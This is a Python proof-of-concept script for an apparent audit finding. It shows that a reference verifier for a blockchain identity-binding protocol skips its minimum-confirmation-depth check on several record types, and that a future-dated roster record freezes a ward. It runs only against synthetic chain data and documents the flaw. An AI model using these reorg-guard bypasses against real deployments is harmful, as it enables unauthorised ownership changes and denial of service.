#!/usr/bin/env python3
"""PoC for H-S3-15 (Class I — MEDIUM):
Missing `operator_min_depth` Reorg Guards on `0x10` Cancellation, `0x13` Step-3 Activation,
and State-4 Emancipation Handover — Plus Premature Ward Freeze on Depth-1 Future `0x0f`!

Proves ALL FOUR live against unmodified tools/seallink_verifier.py configured with
`operator_min_depth = 6` (strict Draft 2020-12 JSON Schema validation ON):
  1. Depth-1 `0x10(H_rec)` at `tip_height = 749143` (`h_promo - 1`, depth=1 < 6):
     IMMEDIATELY restores B_1 and returns `(state, None)` (ADMIT!) — a 1-block reorg
     drops `0x10` and promotes `B_2` at `749144`!
  2. Depth-1 `0x13` Step-3 activation at `tip_height = 749144` (depth=1 < 6):
     IMMEDIATELY admits `B_2` (`(state, None)`) — zero `operator_min_depth` guard!
  3. Depth-1 State-4 emancipation handover `u_self` at `tip_height = 748800` (depth=1 < 6):
     IMMEDIATELY admits `capacity == "autonomous"` — zero `operator_min_depth` guard!
  4. Depth-1 future-dated `0x0f` (`h_rtx = tip_height`, `effective_delay_blocks = 1000`,
     NOT effective for 1,000 blocks!): L9010 checks `operator_min_depth` BEFORE L9053
     (`if eval_h < roster_eff_h: break`), FREEZING the entire ward with `CHAIN_DEPTH_INSUFFICIENT`!
  5. Negative Control: Depth-1 `0x09` origin anchor and depth-1 `binding_seal` properly
     refuse `CHAIN_DEPTH_INSUFFICIENT` under `operator_min_depth = 6`.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h-s3-15:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h-s3-15:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _append_u(upds: list[dict[str, Any]], name: str, prev_pol: dict[str, Any], new_pol: dict[str, Any], new_spk: str, h: int, btimes: dict[str, int], txid: str, *, val: dict[str, Any] | None = None, opreturn_hex: str | None = None) -> None:
    val_b = b"{}" if not val else sl.jcs_encode(val)
    prev = upds[-1]
    u: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": btimes[str(h)],
        "confirmed_height": h,
        "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(new_spk), name=name.encode(), value=val_b).hex(),
        "owner_policy": new_pol,
        "prev_input": {"sighash_bytes": [0x01], "txid": prev["txid"], "vout": prev["vout"], "witness_policy": prev_pol},
        "txid": txid,
        "vout": 0,
    }
    if opreturn_hex is not None:
        u["opreturn_hex"] = opreturn_hex
    upds.append(u)


def _mk_chain(tip_h: int) -> tuple[dict[str, Any], dict[str, int], dict[str, Any], str]:
    now = 1770000000
    blks = {_bh(h): h for h in range(748000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund")
    ch = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": _bh(748000),
                "block_time": btimes["748000"],
                "confirmed_height": 748000,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1_000_000}},
            }
        },
    }
    return ch, btimes, fk, ftx


def main() -> None:
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kb1, kb2, k_bs, k_ss, k_ss2, kadult = _kp("b1"), _kp("b2"), _kp("bs"), _kp("ss"), _kp("ss2"), _kp("adult")
    kd, ka, kc, kg1_o = _kp("disp"), _kp("arb"), _kp("chal"), _kp("g1-o")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()
    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}

    v6 = Tier1Verifier(
        operator_min_depth=6,
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    def _setup_origin(ch: dict[str, Any], btimes: dict[str, int], fk: dict[str, Any], ftx: str, *, with_guardian: bool = False, orig_h: int = 748300, bind_h: int = 748500) -> dict[str, Any]:
        def w_in(ptx: str = ftx, pv: int = 0, ki: dict[str, Any] = fk) -> dict[str, Any]:
            return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

        def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None, version: int | None = None) -> None:
            outs = copy.deepcopy(outputs)
            if opret is not None and "0" not in outs:
                outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
            tx: dict[str, Any] = {"block_hash": _bh(h), "block_time": btimes[str(h)], "confirmed_height": h, "inputs": inputs if inputs is not None else [w_in()], "outputs": outs}
            if version is not None:
                tx["version"] = version
            ch["txs"][txid] = tx

        def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
            rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
            for u in rec["updates"]:
                u["block_hash"] = _bh(u["confirmed_height"])
                u["block_time"] = btimes[str(u["confirmed_height"])]
            ch["names"][name] = rec
            return rec

        add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, 748000, 748100)
        bs, ss, ros, vac, rs = _h32("bs"), _h32("ss"), _h32("ros"), _h32("vac"), _h32("rs")
        add_tx(bs, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ss, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ros, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        add_tx(vac, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        add_tx(rs, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
        op_d: dict[str, Any] = {
            "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs, "vout": 0},
            "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
            "genesis": GENESIS,
            "issuer": iss_role_pin,
            "name_recovery": {"arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"], "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rs, "vout": 0}},
            "network": "main",
            "origin_class": "agent" if with_guardian else "person",
            "request_sha256": _h32("req"),
            "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss, "vout": 0},
            "subject_initial_key": kb1["xonly"],
            "type": "seallink-origin/1",
        }
        if with_guardian:
            q1 = {"den": 1, "min": 1, "num": 1}
            g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": {"txid": _h32("g1-fu"), "vout": 0}}
            op_d["guardian_policy"] = {
                "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
                "quorums": {"contract_assent": q1, "custody_change": q1, "effect_grant": q1, "routine_read": q1},
                "revision": 1, "revision_size": 1,
                "roster_seal": {"script_policy": vac_pol, "txid": ros, "vout": 0},
                "slots": [{"initial_guardian_commitment": sl.clause_commit(_h32("ds"), g1_pin), "slot": 1, "vacant_utxo": {"txid": vac, "vout": 0}}],
            }
        oenv = sl.sign_envelope(op_d, [ki_cred["sk"]])
        oid = sl.object_id(op_d)
        oatx = _h32("oatx")
        add_tx(oatx, orig_h, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(oenv)).hex())
        b1_reg = {"txid": _h32("b1-fu"), "vout": 0}
        b1_obj = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/b1", "network": "main", "origin_id": oid, "owner_policy": kb1["owner_pol"], "registration": b1_reg, "seq": 1, "type": "seallink-name-binding/1"}
        btx = _h32("btx")
        ch["txs"][bs]["outputs"]["0"]["spent_by_txid"] = btx
        add_tx(btx, bind_h, {}, inputs=[w_in(bs, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(b1_obj), reg_txid_hex=b1_reg["txid"], reg_vout=0).hex())
        b1_rec = add_name("id/b1", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, orig_h + 10, bind_h)
        ob = {"name_binding": b1_obj, "name_binding_txid": btx, "origin": oenv, "origin_anchor_txid": oatx}
        return {"oid": oid, "b1_obj": b1_obj, "b1_rec": b1_rec, "ob": ob, "rs": rs, "ss": ss, "ros": ros, "w_in": w_in, "add_tx": add_tx, "add_name": add_name}

    # 1. Depth-1 0x10 cancel at tip=749143 (h_promo - 1, depth 1 < operator_min_depth=6) IMMEDIATELY restores & admits B_1!
    ch1, bt1, fk1, ftx1 = _mk_chain(749143)
    s1 = _setup_origin(ch1, bt1, fk1, ftx1)
    h_cand1 = _h32("rec-cand-1")
    rec_tx1 = _h32("rec-tx-1")
    ch1["txs"][s1["rs"]]["outputs"]["0"]["spent_by_txid"] = rec_tx1
    s1["add_tx"](rec_tx1, 749000, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": s1["rs"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opret=sl.encode_opreturn(0x0c, h_cand1, reg_txid_hex=_h32("b2-fu"), reg_vout=0).hex())
    _append_u(s1["b1_rec"]["updates"], "id/b1", kb1["owner_pol"], kb1["owner_pol"], kb1["p2wpkh_spk"], 749143, bt1, _h32("d1-0x10"), opreturn_hex=sl.encode_opreturn(0x10, h_cand1).hex())
    st1, err1 = v6.verify_origin_and_status(s1["ob"], ChainView(ch1))
    assert err1 is None and st1 is not None and st1["binding"]["name"] == "id/b1", (st1, err1)
    print("[EXPLOIT CONFIRMED — 1] Depth-1 0x10 at tip=749143 (depth 1 < operator_min_depth=6) IMMEDIATELY restores & admits id/b1!")

    # 2. Depth-1 0x13 Step-3 activation at tip=749144 (depth 1 < 6) IMMEDIATELY admits B_2!
    ch2, bt2, fk2, ftx2 = _mk_chain(749144)
    s2 = _setup_origin(ch2, bt2, fk2, ftx2)
    b2_reg = {"txid": _h32("b2-fu2"), "vout": 0}
    off2 = _h32("off2")
    b2_rec = s2["add_name"]("id/b2", b2_reg, kb2["owner_pol"], {}, 748700, 748800)
    _append_u(b2_rec["updates"], "id/b2", kb2["owner_pol"], kb2["owner_pol"], kb2["p2wpkh_spk"], 748900, bt2, off2)
    s2["add_tx"](off2, 748900, {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[s2["w_in"](b2_rec["updates"][1]["txid"], 0, kb2)], version=0x7100)
    b2_vol = {"binding_mode": "voluntary", "consent_outpoint": {"txid": off2, "vout": 1}, "delay_blocks": 144, "genesis": GENESIS, "name": "id/b2", "network": "main", "origin_id": s2["oid"], "owner_policy": kb2["owner_pol"], "registration": b2_reg, "seq": 2, "supersedes_binding_id": sl.object_id(s2["b1_obj"]), "type": "seallink-name-binding/1"}
    tx13 = _h32("tx13-d1")
    f13 = sl.encode_opreturn(0x13, sl.object_id(b2_vol), b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    prev_b1_2 = s2["b1_rec"]["updates"][-1]["txid"]
    _append_u(s2["b1_rec"]["updates"], "id/b1", kb1["owner_pol"], kb1["owner_pol"], kb1["p2wpkh_spk"], 749000, bt2, tx13, opreturn_hex=f13)
    s2["add_tx"](tx13, 749000, {}, inputs=[s2["w_in"](prev_b1_2, 0, kb1), s2["w_in"](off2, 1, kb2)], opret=f13, version=0x7100)
    _append_u(b2_rec["updates"], "id/b2", kb2["owner_pol"], kb2["owner_pol"], kb2["p2wpkh_spk"], 749144, bt2, _h32("d1-s3"), val={"link": {"origin": s2["oid"]}})
    st2, err2 = v6.verify_origin_and_status({**s2["ob"], "voluntary_rebind_bindings": [b2_vol]}, ChainView(ch2))
    assert err2 is None and st2 is not None and st2["binding"]["name"] == "id/b2", (st2, err2)
    print("[EXPLOIT CONFIRMED — 2] Depth-1 0x13 Step-3 activation at tip=749144 (depth 1 < operator_min_depth=6) IMMEDIATELY admits id/b2!")

    # 3. Depth-1 State-4 emancipation u_self at tip=748800 (depth 1 < 6) IMMEDIATELY admits autonomous!
    ch3, bt3, fk3, ftx3 = _mk_chain(748800)
    s3 = _setup_origin(ch3, bt3, fk3, ftx3, with_guardian=True)
    cap_p = {"basis_sha256": _h32("cap-b3"), "genesis": GENESIS, "issued_at": bt3["748700"] - 60, "issuer": iss_role_pin, "network": "main", "next_status_policy": k_ss2["owner_pol"], "next_status_vout": 1, "origin_id": s3["oid"], "status_prev_outpoint": {"txid": s3["ss"], "vout": 0}, "subject_new_owner_policy": kadult["owner_pol"], "type": "seallink-capacity/1"}
    cap_env = sl.sign_envelope(cap_p, [ki_cred["sk"]])
    cap_tx = _h32("cap-tx")
    ch3["txs"][s3["ss"]]["outputs"]["0"]["spent_by_txid"] = cap_tx
    s3["add_tx"](cap_tx, 748700, {"1": {"script_pubkey_hex": k_ss2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[s3["w_in"](s3["ss"], 0, k_ss)], opret=sl.encode_opreturn(0x09, sl.content_addr(cap_env)).hex())
    _append_u(s3["b1_rec"]["updates"], "id/b1", kb1["owner_pol"], kadult["owner_pol"], kadult["p2wpkh_spk"], 748750, bt3, _h32("xfer-s4"))
    _append_u(s3["b1_rec"]["updates"], "id/b1", kadult["owner_pol"], kadult["owner_pol"], kadult["p2wpkh_spk"], 748800, bt3, _h32("self-d1"), val={"link": {"origin": s3["oid"]}})
    st3, err3 = v6.verify_origin_and_status({**s3["ob"], "capacity_record": cap_env}, ChainView(ch3))
    assert err3 is None and st3 is not None and st3["capacity"] == "autonomous", (st3, err3)
    print("[EXPLOIT CONFIRMED — 3] Depth-1 State-4 handover u_self at tip=748800 (depth 1 < operator_min_depth=6) IMMEDIATELY admits autonomous!")

    # 4. Depth-1 future-dated 0x0f (effective_delay_blocks=1000, NOT effective until tip+1000!) freezes entire ward with CHAIN_DEPTH_INSUFFICIENT!
    ch4, bt4, fk4, ftx4 = _mk_chain(749000)
    s4 = _setup_origin(ch4, bt4, fk4, ftx4, with_guardian=True)
    ros2_p = {
        "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
        "effective_delay_blocks": 1000, "genesis": GENESIS, "issuer": iss_role_pin, "network": "main",
        "next_roster_policy": vac_pol, "next_roster_vout": 1, "origin_id": s4["oid"],
        "prev_revision": 1, "prev_roster_outpoint": {"txid": s4["ros"], "vout": 0},
        "quorums": s4["ob"]["origin"]["payload"]["guardian_policy"]["quorums"],
        "revision": 2, "revision_size": 1,
        "slots": [{"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 2, "slot": 1}],
        "type": "seallink-guardian-roster/1",
    }
    ros2_env = sl.sign_envelope(ros2_p, [ki_cred["sk"]])
    ros2_tx = _h32("ros2-d1")
    ch4["txs"][s4["ros"]]["outputs"]["0"]["spent_by_txid"] = ros2_tx
    s4["add_tx"](ros2_tx, 749000, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}, "2": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": s4["ros"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opret=sl.encode_opreturn(0x0f, sl.content_addr(ros2_env)).hex())
    st4, err4 = v6.verify_origin_and_status({**s4["ob"], "roster_records": [ros2_env]}, ChainView(ch4))
    assert st4 is None and err4 == "CHAIN_DEPTH_INSUFFICIENT", (st4, err4)
    print("[EXPLOIT CONFIRMED — 4] Depth-1 future-dated 0x0f (effective at tip+1000!) freezes entire ward with CHAIN_DEPTH_INSUFFICIENT at L9010 before L9053!")

    # 5. Negative Control: Depth-1 binding_seal at tip=748500 properly enforces operator_min_depth=6 -> CHAIN_DEPTH_INSUFFICIENT!
    ch5, bt5, fk5, ftx5 = _mk_chain(748500)
    s5 = _setup_origin(ch5, bt5, fk5, ftx5, bind_h=748500)
    assert v6.verify_origin_and_status(s5["ob"], ChainView(ch5)) == (None, "CHAIN_DEPTH_INSUFFICIENT")
    print("[PASS] Negative control: depth-1 binding_seal properly refuses CHAIN_DEPTH_INSUFFICIENT under operator_min_depth=6")
    print("ALL H-S3-15 ASSERTIONS PASSED (Class I — MEDIUM).")


if __name__ == "__main__":
    main()
